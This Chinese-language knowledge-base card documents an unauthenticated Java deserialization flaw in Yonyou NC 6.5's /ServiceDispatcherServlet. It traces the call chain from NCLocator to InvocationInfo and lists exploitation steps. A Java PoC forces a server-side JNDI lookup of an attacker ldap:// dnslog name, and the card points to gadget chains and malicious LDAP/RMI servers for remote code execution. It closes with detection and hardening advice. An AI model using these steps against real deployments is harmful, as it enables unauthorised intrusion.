---
id: web-java-deser-yonyou-nc65-servicedispatcher-invocationinfo
title: 用友 NC 6.5 /ServiceDispatcherServlet 未授权反序列化：NCLocator 经 RmiNCLocator 把 InvocationInfo 序列化给服务端，服务端反序列化后执行可控 JNDI lookup
type: scenario
domain: web
path: web/java/deserialization
technique: yonyou-nc-servicedispatcher-invocationinfo-deserialization
tags:
- yonyou
- nc
- nc65
- java
- deserialization
- rmi
- servlet
- jndi
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
affected_versions: NC 6.5（原文环境）
verification:
  verified_by: verifier-V988
  verified_at: '2026-11-21T02:10:20+08:00'
  notes: 已对照原文与全部18张图核对；NCLocator#getInstance 走 RmiNCLocator、RmiNCLocator/RemoteContextStub/RemoteMetaContext lookup、RemoteInvocationHandler.sendRequest 中 RemoteUtil.writeObject 发 InvocationInfo、dnslog 回显与服务端栈 CommonServletDispatcher/RMIHandlerImpl 均一致；已修正卡内 lookup 方法归属（getService）与服务端 RemoteUtil.readObject 的不精确表述；原文仅证明 JNDI lookup 可达、未展示 RCE，confidence=medium 合理；affected_versions 保留原文产品版本 NC 6.5；PoC 未在本机复跑
url: /docs/web/java/deserialization/web-java-deser-yonyou-nc65-servicedispatcher-invocationinfo/
draft: false
kb_aliases:
- 用友 NC 反序列化
- 用友NC 6.5 RCE
- ServiceDispatcherServlet
- NCLocator
- RmiNCLocator
- RemoteInvocationHandler
- InvocationInfo
---

## 一句话结论

用友 NC 6.5（UAP）对外暴露的 `/ServiceDispatcherServlet` 是客户端与服务端 RMI 通信入口，服务端对它收到的对象直接做 Java 反序列化；攻击者用 NC 客户端的 `NCLocator` 把 `SERVICEDISPATCH_URL` 指向目标后调用 `lookup()`，框架就会把 `InvocationInfo` 序列化发送到该 Servlet，服务端反序列化该对象并执行 lookup 参数（原文栈显示 `CommonServletDispatcher`/`RMIHandlerImpl`）——原文以 dnslog 收到服务端 DNS 解析证明链路可达，配合服务端 classpath 上的 commons-collections 等 gadget 或 JNDI 远程类加载可进一步到命令执行。

## 原理

- **NC 客户端通信模型**：登录界面（`nc.login.ui.LoginUISupport`）的登录流程里，`getService()` 通过 `NCLocator.getInstance().lookup(SecurityLogManageFacade.class)` 获取远程服务（原文从 `getLoginRequest()` 入手跟踪到该调用）。`NCLocator#getInstance(Properties)` 读取配置：当 `SERVICEDISPATCH_URL`（形如 `http://ip:port/ServiceDispatcherServlet`）非空时，实例化 `nc.bs.framework.rmi.RmiNCLocator` 并放入 `locatorMap`。
- **lookup 的实际动作**：`RmiNCLocator.lookup(name)` 调用 `remoteContext.lookup(name)`；`RemoteContextStub#lookup` 先查 `proxyMap`，未命中则走 `getMetaOnDemand()`，其中 `this.remoteMetaContext.lookup(name)` 是一个动态代理（`RemoteProxyFactory` 创建）。代理的任何方法调用都会进入 `nc.bs.framework.rmi.RemoteInvocationHandler#invoke`，非 `equals/hashCode/toString` 时执行 `sendRequest(method, args)`。
- **序列化发生在客户端侧**：`sendRequest` 构造 `InvocationInfo`，最终 `sendRequest(target, ii, method, args)` 中调用 `RemoteUtil.writeObject(rc.getOutputStream(), ii)`，把 `InvocationInfo`（含方法名与参数）序列化后通过 HTTP 通道发给服务端，再 `RemoteUtil.readObject` 读取服务端返回的序列化 `Result`。
- **服务端反序列化**：服务端由 `nc.bs.framework.comn.serv.CommonServletDispatcher` 接收请求、`nc.bs.framework.rmi.server.RMIHandlerImpl` 处理，读取并反序列化客户端提交的对象。Servlet 不做身份认证，任何能访问该端点的人都可以构造序列化数据，触发反序列化与后续 lookup 逻辑——这就是漏洞的核心：不可信输入进入 Java 原生反序列化 sink。
- **为什么能到危害**：NC 客户端 `external/lib` 下自带 `commons-beanutils-core.jar`、`commons-collections.jar`、`cglib-nodep-2.2.jar`、`XStream_bin.jar`、`spring-core.jar` 等库，服务端同源框架通常也具备这些依赖，可用 CommonsCollections 等 gadget 构造序列化对象；同时 `lookup(name)` 的 name 由攻击者控制，服务端会按该名字做 JNDI 查找，原文用 `ldap://<dnslog>` 类名字让服务端发起 DNS 解析，证明 JNDI 侧也可作为利用面（JNDI 远程类加载取决于目标 JDK 版本与出网条件）。
- **原文验证程度**：PoC 只演示到「服务端按攻击者提供的 lookup 名字发起 DNS 查询（dnslog 收到记录）」，未展示完整的命令执行回显；完整 RCE 需依赖服务端可用 gadget 或 JNDI 注入，故本卡 confidence 为 medium。

## 触发条件

- 目标部署用友 NC 6.5（UAP Server），`/ServiceDispatcherServlet` 可从攻击者网络访问且未加认证/白名单。
- 服务端具备可用的 Java 反序列化 gadget（commons-collections、commons-beanutils、XStream、cglib 等）或可被 JNDI 远程类加载的环境。
- 攻击者能运行 NC 客户端 jar（`NCLogin65.jar` 及 `NCCACHE/CODE/external/lib`）或自行实现等价的 NCLocator 调用，或能直接向端点 POST 序列化数据。

## 利用步骤

1. 访问 `http://target/index.jsp` 确认用友 NC 登录页与版本（原文 UClient 显示 NC6.5）。
2. 获取/分析客户端：安装 UClient 后定位 `NCLogin65.jar` 与 `nc_client_home\NCCACHE\CODE\external\lib`，确认通信库与 gadget 依赖（commons-collections、commons-beanutils-core、XStream_bin、cglib 等）。
3. 编写 Java PoC（原文 `Poc.attack(url, jndipath)`）：构造 `Properties`，`put("SERVICEDISPATCH_URL", url + "/ServiceDispatcherServlet")`，`NCLocator.getInstance(env).lookup(jndipath)`，把 `jndipath` 设为 `ldap://<dnslog 子域>/x` 之类的 JNDI 名字。
4. 运行 PoC，在 dnslog 平台观察服务端发起的 DNS 解析记录，确认 `/ServiceDispatcherServlet` 未授权可达且服务端执行了 lookup（原文记录 `russell.<id>.dnslog.cn`，时间与运行时刻一致）。
5. 进一步利用：按服务端 classpath 选择 gadget（如 CommonsCollections）构造 `InvocationInfo`/lookup 参数对应的序列化载荷，或搭建恶意 LDAP/RMI 服务返回 JNDI Reference 做远程类加载；原文未给出命令执行截图，实战需自行验证。
6. 若客户端 API 可用，可直接用 NC 自带调用链发载荷，避免手工拼 HTTP 序列化格式。

## PoC

```java
package test;

import nc.bs.framework.common.NCLocator;
import java.util.Properties;

public class Poc {
    public static void attack(String url, String jndipath) {
        Properties env = new Properties();
        if (!url.startsWith("http")) {
            url = "http://" + url;
        }
        env.put("SERVICEDISPATCH_URL", url + "/ServiceDispatcherServlet");
        NCLocator locator = NCLocator.getInstance(env);
        locator.lookup(jndipath);   // 由服务端执行 lookup；原文用 ldap://dnslog 验证
    }
}
```

```bash
# 运行后观察 dnslog：
# DNS Query Record: russell.<随机子域>.dnslog.cn  <攻击者出口/目标出口 IP>  2020-08-30 21:32:25
```

说明：PoC 为原文流程的结构化复现，仅证明服务端 JNDI lookup 可达；原文未执行完整 RCE，未在本机复跑；仅用于授权测试。

## 变体与关联

- **入口变体**：除 `NCLocator` 客户端调用外，任何能向 `/ServiceDispatcherServlet` 提交序列化 `InvocationInfo` 的方式（自己实现 HTTP 协议、重放客户端抓包）都等价；服务端 `RMIHandlerImpl` 的解析逻辑是同一个 sink。
- **gadget 变体**：NC 依赖中的 commons-collections、commons-beanutils、XStream、cglib 分别对应不同 ysoserial 链；实际可用性以服务端 classpath 为准。
- **JNDI 变体**：原文的 dnslog 证明 lookup 名字可控；若目标 JDK 允许远程 codebase/Reference，可走 JNDI 注入；否则回到本地 gadget 反序列化。
- **同入口的其他产品/链路**：用友 U8 Cloud 的 `/ServiceDispatcherServlet` 已有两条链——`web-java-component-yonyou-u8-servicedispatcher-invocationinfo-readexternal-cc6`（外层放行 InvocationInfo，靠 `readExternal` 内嵌参数做 CC6/TemplatesImpl 嵌套反序列化）与 `web-java-component-yonyou-u8-serviceDispatcher-invocationinfo-token-file-write`（伪造 token 后反射调用 Bean 写 JSP）；本卡是 NC 6.5 的客户端 `NCLocator` 调用链，PoC 走 `lookup(name)` 由服务端执行 JNDI 查找并以 dnslog 验证，产品版本与利用手法均不同。
- **关联**：Java 原生反序列化与 gadget 的通用原理见 `web/java/deserialization` 下相关卡；同产品另一类问题（`PortalLoginFilter` 绕过）见 `web-generic-auth-yonyou-nc65-portalloginfilter-bypass`；用友 U9 的 .NET BinaryFormatter 反序列化见 `web-dotnet-deser-u9-datatransfer-binaryformatter-rce`；NC 6.5 其他未认证反序列化入口见 `web-java-deser-yonyou-nc-usersynchronizationservlet`、`web-java-deser-yonyou-nc-monitorservlet-defineclass-echo`。

## 检测与防御

- **防御**：升级/打补丁至厂商修复版本；在边界限制 `/ServiceDispatcherServlet` 仅对受信客户端网段开放并加认证/网关；禁用或白名单化 Java 反序列化（JEP 290 ObjectInputFilter、RASP）；移除不必要的 gadget 依赖（commons-collections 等）；JNDI 禁止远程 codebase、限制服务器出站 LDAP/RMI/DNS。
- **检测**：访问日志中 `/ServiceDispatcherServlet` 出现异常来源或非客户端流量；请求体含 Java 序列化魔数 `AC ED 00 05`；NC 服务进程异常发起外部 DNS/LDAP/RMI 连接（dnslog 类域名）；服务端出现 `RMIHandlerImpl`/`CommonServletDispatcher` 相关异常栈；进程异常创建子进程。
- **加固**：NC 部署在应用层代理之后，按客户端版本/IP 做访问控制；对序列化流量做内容检测与阻断；定期核查 NC 版本与官方安全公告。
